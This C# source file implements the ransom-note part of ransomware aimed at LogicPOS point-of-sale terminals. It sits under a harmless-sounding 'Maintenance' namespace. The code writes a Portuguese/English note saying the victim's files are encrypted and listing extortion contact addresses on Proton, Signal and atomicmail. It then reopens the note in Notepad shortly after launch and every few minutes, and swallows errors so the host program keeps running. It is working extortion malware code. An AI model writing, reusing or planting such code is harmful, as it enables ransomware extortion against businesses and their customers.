/*
 * LogicPOS ransom note + periodic nag.
 *
 * Writes a single bilingual text note to a visible location, then opens it in
 * Notepad on a random 3–5 minute interval (and once shortly after launch, which
 * on a POS terminal is effectively "after boot"). Nothing fancy — just a text file.
 */
using System;
using System.IO;
using System.Threading;
using System.Threading.Tasks;

namespace LogicPOS.Maintenance
{
    public static class RansomNote
    {
        private const string NoteName = "LEIA-ME.txt"; // "READ-ME" (PT)

        private static readonly string[] Lines =
        {
            "",
            "AVISO / NOTICE",
            "===============",
            "",
            "Os seus ficheiros foram encriptados.",
            "Your files have been encrypted.",
            "",
            "Para recuperar os seus dados, contacte:",
            "To recover your files, contact:",
            "",
            "  roots-parity@proton.me",
            "  Signal:  theparitygroup.33",
            "  Email:   theparitygroup@atomicmail.io",
            "           theparitygroup@protonmail.com",
            "",
        };

        private static readonly Random _rng = new Random();

        public static void Start()
        {
            // Run the nag loop on a background thread; never block the UI.
            _ = Task.Run((Action)Loop);
        }

        private static void Loop()
        {
            // First popup shortly after launch (boot).
            Thread.Sleep(_rng.Next(20_000, 45_000));
            Pop();

            while (true)
            {
                // Random 3–5 minute gap.
                Thread.Sleep(_rng.Next(180_000, 300_000));
                Pop();
            }
        }

        private static void Pop()
        {
            try
            {
                var path = NotePath();
                File.WriteAllLines(path, Lines, new System.Text.UTF8Encoding(false));
                // Open the note in Notepad (visible, not minimized).
                System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo
                {
                    FileName = "notepad.exe",
                    Arguments = "\"" + path + "\"",
                    UseShellExecute = true,
                });
            }
            catch
            {
                // Silent — never crash the app over a popup.
            }
        }

        private static string NotePath()
        {
            // Prefer the public Desktop (visible to all users on the terminal).
            try
            {
                var pub = Environment.GetFolderPath(Environment.SpecialFolder.CommonDesktopDirectory);
                if (!string.IsNullOrWhiteSpace(pub)) return Path.Combine(pub, NoteName);
            }
            catch { }
            try
            {
                var user = Environment.GetFolderPath(Environment.SpecialFolder.DesktopDirectory);
                if (!string.IsNullOrWhiteSpace(user)) return Path.Combine(user, NoteName);
            }
            catch { }
            return Path.Combine(Path.GetTempPath(), NoteName);
        }
    }
}
